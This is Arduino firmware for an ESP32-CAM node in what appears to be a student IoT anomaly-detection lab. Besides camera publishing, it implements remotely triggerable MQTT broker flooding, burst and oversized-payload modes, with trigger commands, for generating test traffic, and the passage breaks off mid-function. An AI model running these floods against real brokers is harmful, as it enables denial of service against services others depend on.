/*
 * ================================================================
 *  MINT — Node 3 : KAMERA (AI-Thinker ESP32-CAM + OV2640) [FIRMWARE v9.3.3-ATK]
 * ----------------------------------------------------------------
 *  Topik data    : iot/kamera  -> JPEG biner (QoS 0), ~8-16 KB per foto
 *  Topik status  : iot/kamera/status -> "online" (retain) / "offline" (LWT)
 *  Topik perintah: iot/cmd/kamera (khusus node ini) & iot/cmd/all (semua node)
 *  IP statis     : 192.168.7.104  (registry devices.json v9)
 *  Broker        : 192.168.7.101 : 1883 (laptop server, Mosquitto)
 *
 *  BARU v9.3.3-ATK — MODE SERANGAN DI NODE 3 (porting dari Node 1/2/4),
 *  dibangun DI ATAS hotfix anti-brownout v9.2.6 (semua perbaikannya
 *  dipertahankan). Dengan ini keempat node bisa menyerang dari perangkat
 *  asli dan S4 multi-device serentak lewat iot/cmd/all.
 *
 *   CARA PAKAI — pilih salah satu:
 *   A. SERIAL MONITOR Arduino IDE (115200, line ending = Newline):
 *      kabel FTDI tetap terpasang (TX board->RX FTDI, RX board<-TX FTDI,
 *      GND disatukan, board TETAP diberi daya 5V >= 2A terpisah):
 *        STATUS              -> tampilkan mode + statistik serangan
 *        NORMAL / STOP       -> kembali ke mode normal (foto tiap 10 dtk)
 *        S1 [dtk] [rate]     -> flooding    (default 60 dtk @ 100 msg/dtk)
 *        S1N [jumlah] [rate] -> flooding N pesan (default 10.000 @ 100/dtk;
 *                               maks 500.000; berhenti otomatis saat tercapai)
 *        S2 [dtk] [burst]    -> message burst (default 90 dtk; 50 pesan per
 *                               gelombang, maks 2.000; jeda acak 5-15 dtk)
 *        S3 [dtk] [KB]       -> payload oversized (default 60 dtk @ 32 KB
 *                               per pesan, 1 pesan/dtk; maks 47 KB)
 *        S4 [dtk] [rate]     -> flooding topik node ini (default 10 dtk
 *                               @ 50 msg/dtk) — utk S4 multi-device kirim
 *                               perintah yang sama ke SEMUA node (lihat B)
 *        contoh ketik:  S1 60   |   S1 120 150   |   S3 60 32   |   S2 90 200   |   S1N 20000 200
 *   B. TOPIK PERINTAH MQTT (tanpa kabel — node cukup dialiri daya):
 *        mosquitto_pub -h 192.168.7.101 -t iot/cmd/kamera -m "S1:60"
 *        mosquitto_pub -h 192.168.7.101 -t iot/cmd/all    -m "S4:10"
 *      (pemisah spasi ATAU titik dua sama saja; JANGAN pakai -r/retain
 *       agar perintah tidak terulang setiap reconnect)
 *
 *   KHUSUS NODE 3 (CAM) — PENTING:
 *    - Selama serangan pengambilan foto DIJEDA otomatis (kamera idle):
 *      pola trafik node murni pola serangan, dan arus kamera + radio
 *      WiFi tidak menumpuk (anti-brownout). Foto lanjut sendiri setelah
 *      kembali NORMAL.
 *    - Pesan serangan berupa JSON bertanda "atk":1 (bukan JPEG) ->
 *      preview kamera di dashboard tampak kosong/garis saat serangan,
 *      normal kembali setelah selesai. Filter Wireshark: mqtt contains "atk":1
 *    - S3 dari node ini default 32 KB/pesan (node lain hanya 8 KB karena
 *      tanpa PSRAM) dan MAKS 47 KB — batas keras buffer PubSubClient 48 KB.
 *      Skenario S3 penuh 200-300 KB sesuai Tabel 3.6.2 proposal tetap
 *      dijalankan dari laptop server:
 *        python scripts\attack_sim.py S3 --target iot/kamera --size 250
 *    - Tiap 5 dtk selama serangan, Serial mencetak progres (terkirim/
 *      gagal) — supaya jelas serangan benar-benar sedang berjalan.
 *    - Arduino IDE: Tools > PSRAM: "enabled" (S3 32 KB + buffer ganda
 *      kamera memakai PSRAM; bila PSRAM tidak terdeteksi, S3 otomatis
 *      dibatasi 8 KB dan kamera pakai 1 buffer DRAM).
 *    - Bila brownout muncul saat S1 rate tinggi, turunkan rate
 *      (mis. S1 60 50) dan perkuat suplai — lihat catatan daya di bawah.
 *
 *   PENGAMAN ETIKA & STABILITAS (sama dengan node lain):
 *    - durasi serangan dibatasi otomatis MAKS 600 dtk (v9.3.3) lalu kembali NORMAL
 *    - perintah serangan DITOLAK bila MQTT belum tersambung
 *    - saat serangan selesai, statistik tercetak di Serial Monitor
 *      (pesan terkirim / gagal / rate efektif) — siap dipakai di laporan
 *      Bab 6 dan dicocokkan dengan hasil pcap
 *    - parameter default SAMA PERSIS dengan scripts/attack_sim.py
 *      v9.3.3: durasi maks 600 dtk; rate maks 1000; S2 burst diatur
 *      (maks 2.000/gelombang); mode baru S1N = serang N pesan langsung.
 *      (S1: 100 msg/dtk 60 dtk; S1N: 10.000 pesan; S2: burst 50, maks 2.000;
 *       S4: 50 msg/dtk 10 dtk) — kecuali S3 yang dibatasi buffer node.
 *
 *  DIPERTAHANKAN DARI HOTFIX v9.2.6 — ANTI-BROWNOUT + KECEPATAN:
 *   1. Daya pancar WiFi diturunkan 19,5 dBm -> 11 dBm (WiFi.setTxPower).
 *      Lonjakan arus radio WiFi adalah puncak beban ESP32-CAM dan
 *      pemicu utama brownout; jarak lab tetap aman pada 11 dBm.
 *   2. Init BERTAHAP: kamera -> jeda 800 ms -> WiFi -> MQTT -> foto
 *      pertama ditunda 1,5 dtk, agar puncak beban tidak menumpuk serentak.
 *   3. Foto VGA 640x480 (bukan SVGA): JPEG ~8-16 KB (separuhnya) ->
 *      kirim lebih cepat, lonjakan TX lebih pendek, dashboard lebih fresh.
 *   4. Buffer ganda fb_count=2 di PSRAM (bila tersedia) + GRAB_LATEST:
 *      yang dikirim selalu frame TERMUTAKHIR -> terasa jauh lebih realtime.
 *   5. Socket timeout 4 dtk + publish diulang 1x bila gagal.
 *   6. Banner versi di Serial Monitor — pastikan tercetak "v9.3.3-ATK"
 *      setelah upload, agar jelas firmware baru sudah benar terpasang.
 *
 *  PERBAIKAN v9.1 (tetap berlaku):
 *   1. IP statis .104 SESUAI devices.json + kredensial WiFi disamakan
 *      dengan node lain.
 *   2. Kamera gagal init TIDAK lagi mengganggu koneksi: node tetap
 *      online & kirim status; foto menyusul setelah kamera pulih.
 *   3. Re-init kamera otomatis setelah 5x gagal ambil frame.
 *   4. xclk 10 MHz (lebih stabil dari 20 MHz pada banyak unit CAM).
 *   5. Fallback DHCP bila IP statis gagal + WiFi.setSleep(false).
 *   6. Self-healing: WiFi >60 dtk -> reconnect; MQTT >5 menit -> restart.
 *
 *  CATATAN PENTING HARDWARE (BILA NODE 3 MASIH BROWNOUT):
 *   Brownout = tegangan suplai JATUH saat beban puncak. Firmware ini
 *   sudah menekan puncak beban, tetapi akar masalahnya tetap DAYA:
 *   - WAJIB 5V >= 2A masuk pin 5V (charger HP 5V/2A memadai).
 *     JANGAN ambil daya dari pin 3.3V adapter FTDI (hanya ~50-100 mA).
 *   - Tambah kapasitor elektrolit 470-1000 uF antara 5V dan GND,
 *     sedekat mungkin ke pin board (peredam lonjakan arus).
 *   - Kabel power pendek & tebal; hindari rel power breadboard tipis.
 *   - GND adaptor daya & GND FTDI (upload/Serial) HARUS disatukan.
 *   - JANGAN mematikan brownout detector lewat software — itu hanya
 *     menutup gejala, board tetap tidak stabil dan flash bisa rusak.
 *   - Flashing: tahan GPIO0 ke GND saat upload, lepas lalu tekan RST.
 *   - LED merah bawaan (GPIO 33, aktif-RENDAH) dipakai indikator status.
 *
 *  Library: PubSubClient (Nick O'Leary).
 *  Board: "AI Thinker ESP32-CAM" | Tools > PSRAM: enabled | Serial 115200
 * ================================================================
 */

// ---------------------- KONFIGURASI (EDIT INI) ----------------------
const char* WIFI_SSID  = "Kelompok7PBL";       // <-- GANTI: nama WiFi lab
const char* WIFI_PASS  = "12341234";    // <-- GANTI: password WiFi lab

IPAddress NODE_IP  (192, 168, 7, 104);     // ESP32-3 (devices.json)
IPAddress NODE_GW  (192, 168, 7, 1);
IPAddress NODE_MASK(255, 255, 255, 0);
IPAddress NODE_DNS (192, 168, 7, 1);

const char* MQTT_HOST = "192.168.7.101";   // laptop server (broker)
const int   MQTT_PORT = 1883;

const char* TOPIC_DATA     = "iot/kamera";
const char* TOPIC_STATUS   = "iot/kamera/status";
const char* TOPIC_CMD      = "iot/cmd/kamera";  // perintah khusus node ini
const char* TOPIC_CMD_ALL  = "iot/cmd/all";     // perintah semua node (S4)
const char* CLIENT_ID      = "mint-node3-kamera";

const uint32_t INTERVAL_MS = 10000UL;      // foto tiap 10 dtk (baseline v9)

// LED merah di belakang board CAM: aktif RENDAH
#define PIN_LED    33
#define LED_ON     LOW
#define LED_OFF    HIGH

// ------------------- konfigurasi mode serangan ----------------------
const uint16_t ATK_MAX_DURASI = 600;         // detik — batas etika uji (v9.3.3)
const uint16_t ATK_RATE_MAX   = 1000;        // msg/dtk maksimum (laju nyata
                                            // ESP32 ±200-400/dtk; 1000 = penuh)
const uint16_t ATK_S2_BURST_DEF = 50;        // S2: pesan per gelombang burst
const uint16_t ATK_S2_BURST_MAX = 2000;      // S2: maks pesan per gelombang
const uint32_t ATK_MAX_JUMLAH   = 500000UL;  // S1N: maks total pesan sekali jalan
const uint16_t ATK_S3_KB_DEF  = 32;          // node ber-PSRAM: 32 KB/pesan
const size_t   ATK_BUF        = 48 * 1024;   // buffer MQTT (JPEG + S3 47 KB)
// ---------------------------------------------------------------------

#include "esp_camera.h"
#include <WiFi.h>
#include <PubSubClient.h>
#include <esp_system.h>                     // esp_random() utk benih acak

/* ---------- Pin AI-Thinker ESP32-CAM (standar) ---------- */
#define PWDN_GPIO_NUM  32
#define RESET_GPIO_NUM -1
#define XCLK_GPIO_NUM   0
#define SIOD_GPIO_NUM  26
#define SIOC_GPIO_NUM  27
#define Y9_GPIO_NUM    35
#define Y8_GPIO_NUM    34
#define Y7_GPIO_NUM    39
#define Y6_GPIO_NUM    36
#define Y5_GPIO_NUM    21
#define Y4_GPIO_NUM    19
#define Y3_GPIO_NUM    18
#define Y2_GPIO_NUM     5
#define VSYNC_GPIO_NUM 25
#define HREF_GPIO_NUM  23
#define PCLK_GPIO_NUM  22

WiFiClient net;
PubSubClient mqtt(net);

bool   camOk = false, pakaiStatis = true;
uint8_t gagalFrame = 0;
uint32_t tWiFiDown = 0, tMqttDown = 0, tCobaMqtt = 0, lastPub = 0;

/* ------------------------ state mode serangan ---------------------- */
enum ModeSerangan { MD_NORMAL, MD_BANJIR, MD_BURST, MD_OVERSIZE };
ModeSerangan mode = MD_NORMAL;

uint32_t atk_t0 = 0, atk_dur = 0, atk_lastMsg = 0, atk_lastProg = 0;
uint16_t atk_rate = 100, atk_kb = ATK_S3_KB_DEF;
uint32_t atk_kirim = 0, atk_gagal = 0;
uint16_t atk_burstSisa = 0;      // sisa pesan pada burst S2 yang berjalan
uint32_t atk_burstBerikut = 0;   // waktu mulai burst S2 berikutnya
uint16_t atk_burstN       = ATK_S2_BURST_DEF; // S2: besar burst aktif (v9.3.3)
uint32_t atk_target       = 0;   // S1N: 0 = mode durasi; >0 = target pesan
String   atk_payload;            // payload S3 (dibangun sekali di awal)

// statistik serangan terakhir (ditampilkan perintah STATUS)
uint32_t st_kirim = 0, st_gagal = 0, st_durasi = 0;
String   st_nama  = "-";

String barisSerial = "";         // akumulator perintah dari Serial Monitor

void setLED(bool nyala) { digitalWrite(PIN_LED, nyala ? LED_ON : LED_OFF); }

/* ---------- Kamera: init + re-init pemulihan ---------- */
bool initKamera() {
  camera_config_t cfg = {};
  cfg.ledc_channel = LEDC_CHANNEL_0;
  cfg.ledc_timer   = LEDC_TIMER_0;
  cfg.pin_d0 = Y2_GPIO_NUM;  cfg.pin_d1 = Y3_GPIO_NUM;
  cfg.pin_d2 = Y4_GPIO_NUM;  cfg.pin_d3 = Y5_GPIO_NUM;
  cfg.pin_d4 = Y6_GPIO_NUM;  cfg.pin_d5 = Y7_GPIO_NUM;
  cfg.pin_d6 = Y8_GPIO_NUM;  cfg.pin_d7 = Y9_GPIO_NUM;
  cfg.pin_xclk = XCLK_GPIO_NUM;
  cfg.pin_pclk = PCLK_GPIO_NUM;
  cfg.pin_vsync = VSYNC_GPIO_NUM;
  cfg.pin_href  = HREF_GPIO_NUM;
  cfg.pin_sccb_sda = SIOD_GPIO_NUM;
  cfg.pin_sccb_scl = SIOC_GPIO_NUM;
  cfg.pin_pwdn  = PWDN_GPIO_NUM;
  cfg.pin_reset = RESET_GPIO_NUM;
  cfg.xclk_freq_hz = 10000000;            // 10 MHz: lebih stabil (fix v9.1)
  cfg.pixel_format = PIXFORMAT_JPEG;
  cfg.frame_size   = FRAMESIZE_VGA;       // 640x480 -> JPEG ~8-16 KB (v9.2.6)
  cfg.jpeg_quality = 12;                  // 10-63; makin kecil makin besar
  if (psramFound()) {                     // buffer ganda di PSRAM (v9.2.6)
    cfg.fb_count    = 2;
    cfg.fb_location = CAMERA_FB_IN_PSRAM;
  } else {
    cfg.fb_count    = 1;
    cfg.fb_location = CAMERA_FB_IN_DRAM;
  }
  cfg.grab_mode    = CAMERA_GRAB_LATEST;  // selalu ambil frame termutakhir
  return esp_camera_init(&cfg) == ESP_OK;
}

/* ---------- WiFi: statis -> fallback DHCP -> auto-reconnect ---------- */
void sambungkanWiFi() {
  WiFi.mode(WIFI_STA);
  WiFi.setSleep(false);                   // frame/MQTT tidak tersendat
  WiFi.setTxPower(WIFI_POWER_11dBm);      // v9.2.6: tekan puncak arus radio
                                          // (anti-brownout; jarak lab aman)
  if (pakaiStatis) WiFi.config(NODE_IP, NODE_GW, NODE_MASK, NODE_DNS);
  WiFi.begin(WIFI_SSID, WIFI_PASS);
  Serial.printf("[WiFi] menyambung ke \"%s\" (%s) ", WIFI_SSID,
                pakaiStatis ? "IP statis" : "DHCP");
  uint32_t t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 20000UL) {
    delay(250); Serial.print(".");
  }
  if (WiFi.status() == WL_CONNECTED) {
    Serial.printf(" OK — IP: %s\n", WiFi.localIP().toString().c_str());
    if (!pakaiStatis)
      Serial.println("[WiFi] CATAT: IP DHCP di atas, perbarui devices.json");
  } else if (pakaiStatis) {
    Serial.println("\n[WiFi] GAGAL dengan IP statis (bentrok?) — coba DHCP...");
    pakaiStatis = false;
    WiFi.disconnect(true, true);
    delay(300);
    sambungkanWiFi();
  } else {
    Serial.println("\n[WiFi] masih gagal — cek SSID/password, ulangi nanti");
  }
}

/* ---------- MQTT: LWT + langganan topik perintah + diagnostik ------- */
bool sambungkanMQTT() {
  Serial.printf("[MQTT] menyambung ke %s:%d ... ", MQTT_HOST, MQTT_PORT);
  if (mqtt.connect(CLIENT_ID, TOPIC_STATUS, 0, true, "offline")) {
    mqtt.publish(TOPIC_STATUS, "online", true);   // lahir sebagai online
    mqtt.subscribe(TOPIC_CMD);                    // perintah khusus node ini
    mqtt.subscribe(TOPIC_CMD_ALL);                // perintah serentak (S4)
    Serial.println("TERHUBUNG (LWT aktif, perintah aktif)");
    // v9.2.6: foto pertama menyusul ~1,5 dtk — beri waktu suplai stabil
    // setelah lonjakan arus connect WiFi+MQTT.
    lastPub = millis() - INTERVAL_MS + 1500UL;
    return true;
  }
  int rc = mqtt.state();
  Serial.printf("\n[MQTT] gagal rc=%d — ", rc);
  if      (rc == -2) Serial.println("broker tidak terjangkau: cek IP broker/"
                                    "Mosquitto jalan/ping 192.168.7.101");
  else if (rc == -3) Serial.println("koneksi TCP terputus");
  else if (rc == -4) Serial.println("timeout: sinyal WiFi lemah/broker sibuk");
  else               Serial.println("periksa jaringan & broker");
  return false;
}

/* ---------- Perawatan koneksi: dipanggil tiap loop ---------- */
void rawatKoneksi() {
  uint32_t kini = millis();

  if (WiFi.status() != WL_CONNECTED) {
    setLED(false);
    if (tWiFiDown == 0) tWiFiDown = kini;
    if (kini - tWiFiDown > 60000UL) {            // self-healing WiFi
      Serial.println("[WiFi] terputus >60 dtk — menyambung ulang...");
      tWiFiDown = 0;
      sambungkanWiFi();
    }
    return;                                      // tanpa WiFi tak ada MQTT
  }
  tWiFiDown = 0;

  if (!mqtt.connected()) {
    setLED(false);
    if (tMqttDown == 0) tMqttDown = kini;
    if (kini - tMqttDown > 300000UL) {           // self-healing total
      Serial.println("[MQTT] mati >5 menit — me-restart ESP32...");
      ESP.restart();
    }
    if (kini - tCobaMqtt >= 3000UL) {            // coba tiap 3 dtk
      tCobaMqtt = kini;
      if (sambungkanMQTT()) tMqttDown = 0;
    }
    return;
  }
  tMqttDown = 0;
  setLED(true);
  mqtt.loop();       // juga memproses pesan masuk topik perintah
}

/* ==================== BLOK SERANGAN (v9.3.3-ATK) ====================
 * Porting dari Node 1/2/4; parameter & pengaman identik.
 * Khusus node ini: foto dijeda selama serangan, S3 dari PSRAM.       */

const char* namaMode() {
  switch (mode) {
    case MD_BANJIR:   return "SERANGAN S1/S4 (flooding)";
    case MD_BURST:    return "SERANGAN S2 (message burst)";
    case MD_OVERSIZE: return "SERANGAN S3 (payload oversized)";
    default:          return "NORMAL (foto tiap 10 dtk)";
  }
}

void tampilkanStatus() {
  Serial.println("-------------------- STATUS NODE 3 --------------------");
  Serial.printf("Mode     : %s\n", namaMode());
  Serial.printf("WiFi     : %s (RSSI %d dBm)\n",
                WiFi.localIP().toString().c_str(), WiFi.RSSI());
  Serial.printf("MQTT     : %s | broker %s:%d\n",
                mqtt.connected() ? "TERHUBUNG" : "PUTUS",
                MQTT_HOST, MQTT_PORT);
  Serial.printf("Kamera   : %s | PSRAM: %s\n",
                camOk ? "OK" : "GAGAL (re-init otomatis)",
                psramFound() ? "ada" : "TIDAK ada");
  Serial.printf("Uptime   : %lu dtk\n", (unsigned long)(millis() / 1000UL));
  if (mode != MD_NORMAL)
    Serial.printf("Serangan : berjalan — %lu/%lu dtk, %lu terkirim, "
                  "%lu gagal (foto dijeda)\n",
                  (unsigned long)((millis() - atk_t0) / 1000UL),
                  (unsigned long)(atk_dur / 1000UL),
                  (unsigned long)atk_kirim, (unsigned long)atk_gagal);
  Serial.printf("Terakhir : %s — %lu terkirim, %lu gagal, %lu dtk\n",
                st_nama.c_str(), (unsigned long)st_kirim,
                (unsigned long)st_gagal, (unsigned long)st_durasi);
  Serial.println("Perintah : S1 [dtk] [rate] | S1N [jumlah] [rate] | S2 [dtk] [burst] | S3 [dtk] [KB] |");
  Serial.println("           S4 [dtk] [rate] | NORMAL | STATUS");
  Serial.println("           (Serial Monitor ini / topik iot/cmd/kamera /");
  Serial.println("            iot/cmd/all)");
  Serial.println("--------------------------------------------------------");
}

void mulaiSerangan(ModeSerangan m, uint16_t dtk, uint16_t rate, uint16_t kb,
                   uint32_t jumlah, uint16_t burst, const char* nama) {
  if (!mqtt.connected()) {
    Serial.println("[ATK] DITOLAK — MQTT belum tersambung, perintah diabaikan");
    return;
  }
  if (dtk < 1)              dtk = 1;
  if (dtk > ATK_MAX_DURASI) dtk = ATK_MAX_DURASI;   // pengaman etika
  if (rate < 1)             rate = 1;
  if (rate > ATK_RATE_MAX)  rate = ATK_RATE_MAX;
  if (burst < 1)                burst = ATK_S2_BURST_DEF;
  if (burst > ATK_S2_BURST_MAX) burst = ATK_S2_BURST_MAX;
  if (jumlah > ATK_MAX_JUMLAH)  jumlah = ATK_MAX_JUMLAH;

  mode        = m;
  atk_t0      = millis();
  atk_dur     = (uint32_t)dtk * 1000UL;
  atk_rate    = rate;
  atk_kb      = kb;
  atk_kirim   = 0;
  atk_gagal   = 0;
  atk_lastMsg = 0;
  atk_lastProg = 0;
  atk_burstN       = burst;               // v9.3.3: besar burst diatur
  atk_target       = jumlah;              // v9.3.3: S1N (>0 = target pesan)
  atk_burstSisa    = (m == MD_BURST) ? burst : 0;  // burst pertama langsung
  atk_burstBerikut = 0;

  if (m == MD_OVERSIZE) {          // bangun payload besar SEKALI di awal
    atk_payload = "";
    atk_payload.reserve((size_t)kb * 1024UL);
    for (uint32_t i = 0; i < (uint32_t)kb * 1024UL; i++)
      atk_payload += (char)random('A', 'Z' + 1);
    Serial.printf("[ATK S3] payload %u KB dibangun di %s\n",
                  (unsigned)kb, psramFound() ? "PSRAM" : "RAM internal");
  }

  Serial.println();
  Serial.println("[ATK] ==================================================");
  Serial.printf("[ATK]  MULAI %s — %u dtk", nama, (unsigned)dtk);
  if (m == MD_BANJIR)   Serial.printf(" @ %u msg/dtk", (unsigned)rate);
  if (m == MD_OVERSIZE) Serial.printf(" @ %u KB/pesan", (unsigned)kb);
  if (atk_target > 0) Serial.printf(" — target %lu pesan",
                                    (unsigned long)atk_target);
  if (m == MD_BURST)  Serial.printf(" — %u pesan/gelombang",
                                    (unsigned)atk_burstN);
  Serial.println();
  Serial.println("[ATK]  HANYA utk jaringan lab terisolasi MINT (etika uji)");
  Serial.println("[ATK]  Otomatis berhenti & kembali NORMAL saat selesai.");
  Serial.println("[ATK]  Foto DIJEDA selama serangan; progres tiap 5 dtk.");
  Serial.println("[ATK] ==================================================");
}

void selesaiSerangan() {
  uint32_t durasi = (millis() - atk_t0) / 1000UL;
  if (durasi == 0) durasi = 1;
  st_kirim  = atk_kirim;
  st_gagal  = atk_gagal;
  st_durasi = durasi;
  st_nama   = (mode == MD_BANJIR)   ? "S1/S4 flooding"
            : (mode == MD_BURST)    ? "S2 burst"
            : (mode == MD_OVERSIZE) ? "S3 oversized" : "-";
  Serial.printf("\n[ATK SELESAI] %lu pesan terkirim, %lu gagal, %lu dtk "
                "-> efektif %.1f msg/dtk\n",
                (unsigned long)atk_kirim, (unsigned long)atk_gagal,
                (unsigned long)durasi, atk_kirim / (float)durasi);
  Serial.println("[ATK] Node kembali NORMAL (foto lanjut otomatis). Cek "
                 "dashboard PPS/Anomali dan notifikasi Telegram.\n");
  mode = MD_NORMAL;
  atk_payload = "";                       // bebaskan PSRAM/RAM
  // v9.2.6: foto pertama pasca-serangan menyusul ~1,5 dtk — beri waktu
  // suplai stabil setelah lonjakan arus radio saat menyerang.
  lastPub = millis() - INTERVAL_MS + 1500UL;
}

/* Satu pesan serangan kecil (S1/S2/S4): JSON acak + penanda "atk":1 */
void kirimPesanSerangan() {
  char buf[128];
  int kbX1 = random(4, 16);               // 4-15 "KB" foto palsu
  snprintf(buf, sizeof(buf),
           "{\"device\":\"ESP32-3\",\"sensor\":\"OV2640\","
           "\"ukuran_kb\":%d,\"event\":\"atk\","
           "\"seq\":%lu,\"atk\":1}",
           kbX1, (unsigned long)(atk_kirim + 1));
  if (mqtt.publish(TOPIC_DATA, buf)) {
    atk_kirim++;
    // LED berkedip cepat = sedang menyerang. Berbasis waktu agar bekerja
    // pada LED aktif-RENDAH (CAM) maupun aktif-TINGGI (node lain).
    setLED((millis() / 100) % 2 == 0);
  } else {
    atk_gagal++;
  }
}

/* S1 / S4 : flooding dengan rate konstan */
void loopBanjir() {
  uint32_t kini = millis();
  if (atk_target > 0 && atk_kirim + atk_gagal >= atk_target) {
    selesaiSerangan();                   // S1N: jumlah pesan tercapai
    return;
  }
  if (kini - atk_t0 >= atk_dur) { selesaiSerangan(); return; }
  uint32_t jeda = 1000UL / atk_rate;
  if (jeda == 0) jeda = 1;
  if (kini - atk_lastMsg >= jeda) {
    atk_lastMsg = kini;
    kirimPesanSerangan();
  }
}

/* S2 : burst N pesan kilat lalu jeda acak 5-15 dtk, berulang s.d. durasi habis */
void loopBurst() {
  uint32_t kini = millis();
  if (kini - atk_t0 >= atk_dur) { selesaiSerangan(); return; }
  if (atk_burstSisa > 0) {
    kirimPesanSerangan();
    if (--atk_burstSisa == 0) {
      atk_burstBerikut = kini + random(5000, 15000);
      Serial.printf("[ATK S2] burst %u pesan selesai (total %lu) — jeda "
                    "acak, burst berikutnya sebentar lagi...\n",
                    (unsigned)atk_burstN, (unsigned long)atk_kirim);
    }
    delay(2);                            // ledakkan burst secepatnya
  } else if (atk_burstBerikut != 0 && kini >= atk_burstBerikut) {
    atk_burstSisa    = atk_burstN;
    atk_burstBerikut = 0;
  }
}

/* S3 : satu payload besar (KB) setiap detik */
void loopOversize() {
  uint32_t kini = millis();
  if (kini - atk_t0 >= atk_dur) { selesaiSerangan(); return; }
  if (atk_lastMsg == 0 || kini - atk_lastMsg >= 1000UL) {
    atk_lastMsg = kini;
    if (mqtt.publish(TOPIC_DATA, atk_payload.c_str())) {
      atk_kirim++;
      setLED((millis() / 100) % 2 == 0);  // kedip 5 Hz = sedang menyerang
    } else {
      atk_gagal++;
      Serial.printf("[ATK S3] publish GAGAL (total gagal %lu) — cek buffer "
                    "firmware / message_size mosquitto\n",
                    (unsigned long)atk_gagal);
    }
  }
}

/* Progres tiap 5 dtk selama serangan — bukti hidup di Serial Monitor */
void laporanMaju() {
  if (mode == MD_NORMAL) return;
  uint32_t kini = millis();
  if (kini - atk_lastProg >= 5000UL) {
    atk_lastProg = kini;
    if (atk_target > 0)
      Serial.printf("[ATK] +%lu dtk: %lu/%lu pesan, %lu gagal\n",
                    (unsigned long)((kini - atk_t0) / 1000UL),
                    (unsigned long)atk_kirim, (unsigned long)atk_target,
                    (unsigned long)atk_gagal);
    else
      Serial.printf("[ATK] +%lu dtk: %lu terkirim, %lu gagal\n",
                    (unsigned long)((kini - atk_t0) / 1000UL),
                    (unsigned long)atk_kirim, (unsigned long)atk_gagal);
  }
}

/* Parser perintah — dipakai bersama oleh Serial Monitor & topik perintah.
   Format: "S1 60 100" / "S1:60:100" / "NORMAL" / "STATUS"               */
void jalankanPerintah(String cmd, const char* sumber) {
  cmd.trim();
  if (cmd.length() == 0) return;
  cmd.replace(':', ' ');                 // "S1:60" -> "S1 60"
  cmd.trim();
  cmd.toUpperCase();

  int p = cmd.indexOf(' ');
  String kode = (p > 0) ? cmd.substring(0, p) : cmd;
  long a1 = 0, a2 = 0;
  if (p > 0) {
    int q = cmd.indexOf(' ', p + 1);
    a1 = cmd.substring(p + 1, (q > 0) ? q : (int)cmd.length()).toInt();
    if (q > 0) a2 = cmd.substring(q + 1).toInt();
  }
  Serial.printf("[CMD] dari %s: %s\n", sumber, cmd.c_str());

  if (kode == "STATUS") {
    tampilkanStatus();
  } else if (kode == "NORMAL" || kode == "STOP") {
    if (mode != MD_NORMAL) selesaiSerangan();
    else Serial.println("[CMD] node memang sudah NORMAL");
  } else if (kode == "S1") {
    mulaiSerangan(MD_BANJIR, (a1 > 0) ? a1 : 60, (a2 > 0) ? a2 : 100,
                  0, 0, ATK_S2_BURST_DEF,
                  "S1 high-frequency publish (flooding)");
  } else if (kode == "S1N") {
    uint32_t jumlah = (a1 > 0) ? (uint32_t)a1 : 10000UL;  // total pesan
    uint16_t rt     = (a2 > 0) ? (uint16_t)a2 : 100;      // msg/dtk
    uint16_t dtk    = (uint16_t)(jumlah / rt + 15);       // jendela+margin
    mulaiSerangan(MD_BANJIR, dtk, rt, 0, jumlah, ATK_S2_BURST_DEF,
                  "S1N flooding berbasis jumlah paket");
  } else if (kode == "S4") {
    mulaiSerangan(MD_BANJIR, (a1 > 0) ? a1 : 10, (a2 > 0) ? a2 : 50,
                  0, 0, ATK_S2_BURST_DEF, "S4 flooding topik node ini");
  } else if (kode == "S2") {
    mulaiSerangan(MD_BURST, (a1 > 0) ? a1 : 90, 0, 0, 0,
                  (a2 > 0) ? a2 : ATK_S2_BURST_DEF,
                  "S2 message burst (jeda acak 5-15 dtk)");
  } else if (kode == "S3") {
    uint16_t kb = (a2 > 0) ? a2 : ATK_S3_KB_DEF;
    if (kb > (ATK_BUF / 1024) - 1) kb = (ATK_BUF / 1024) - 1;  // muat buffer
    if (!psramFound() && kb > 8) {           // tanpa PSRAM: jangan paksa RAM
      kb = 8;
      Serial.println("[ATK S3] PSRAM tidak terdeteksi — dibatasi 8 KB "
                     "(cek Tools > PSRAM: enabled)");
    }
    mulaiSerangan(MD_OVERSIZE, (a1 > 0) ? a1 : 60, 0, kb,
                  0, ATK_S2_BURST_DEF, "S3 payload abnormal / oversized");
  } else {
    Serial.println("[CMD] tidak dikenal. Yang valid: STATUS | NORMAL | "
                   "S1 [dtk] [rate] | S1N [jumlah] [rate] | S2 [dtk] [burst] | S3 [dtk] [KB] | "
                   "S4 [dtk] [rate]");
  }
}

/* Baca perintah dari Serial Monitor (non-blocking, per baris) */
void bacaSerial() {
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      if (barisSerial.length() > 0) {
        jalankanPerintah(barisSerial, "SERIAL MONITOR");
        barisSerial = "";
      }
    } else {
      barisSerial += c;
    }
  }
}

/* Callback: pesan masuk pada topik perintah (iot/cmd/kamera | iot/cmd/all) */
void saatPerintahMasuk(char* topic, byte* payload, unsigned int len) {
  String cmd;
  cmd.reserve(len);
  for (unsigned int i = 0; i < len; i++) cmd += (char)payload[i];
  jalankanPerintah(cmd, topic);
}

/* ==================== MODE NORMAL (logika v9.2.6) ====================
 * Dijaga identik dengan hotfix v9.2.6: re-init kamera, publish ulang 1x,
 * frame termutakhir. TIDAK dipanggil saat mode serangan berjalan.      */
void loopNormal() {
  if (millis() - lastPub < INTERVAL_MS) return;
  lastPub = millis();

  if (!camOk) {                       // coba pulihkan kamera tiap interval
    camOk = initKamera();
    if (!camOk) { Serial.println("[CAM] re-init masih gagal"); return; }
    Serial.println("[CAM] kamera pulih lewat re-init");
  }

  camera_fb_t *fb = esp_camera_fb_get();
  if (!fb) {
    Serial.println("[CAM] ambil frame gagal");
    if (++gagalFrame >= 5) {          // pemulihan total kamera (v9.1)
      Serial.println("[CAM] 5x gagal — deinit + init ulang...");
      esp_camera_deinit();
      camOk = initKamera();
      gagalFrame = 0;
    }
    return;
  }
  gagalFrame = 0;

  bool ok = mqtt.publish(TOPIC_DATA, fb->buf, fb->len);   // JPEG, QoS 0
  if (!ok) {                          // v9.2.6: ulangi sekali bila gagal
    Serial.println("[PUBLISH] gagal — coba ulang 1x...");
    delay(200);
    ok = mqtt.publish(TOPIC_DATA, fb->buf, fb->len);
  }
  Serial.printf("[PUBLISH] JPEG %u KB -> %s (%s)\n",
                fb->len / 1024, TOPIC_DATA, ok ? "ok" : "GAGAL");
  esp_camera_fb_return(fb);
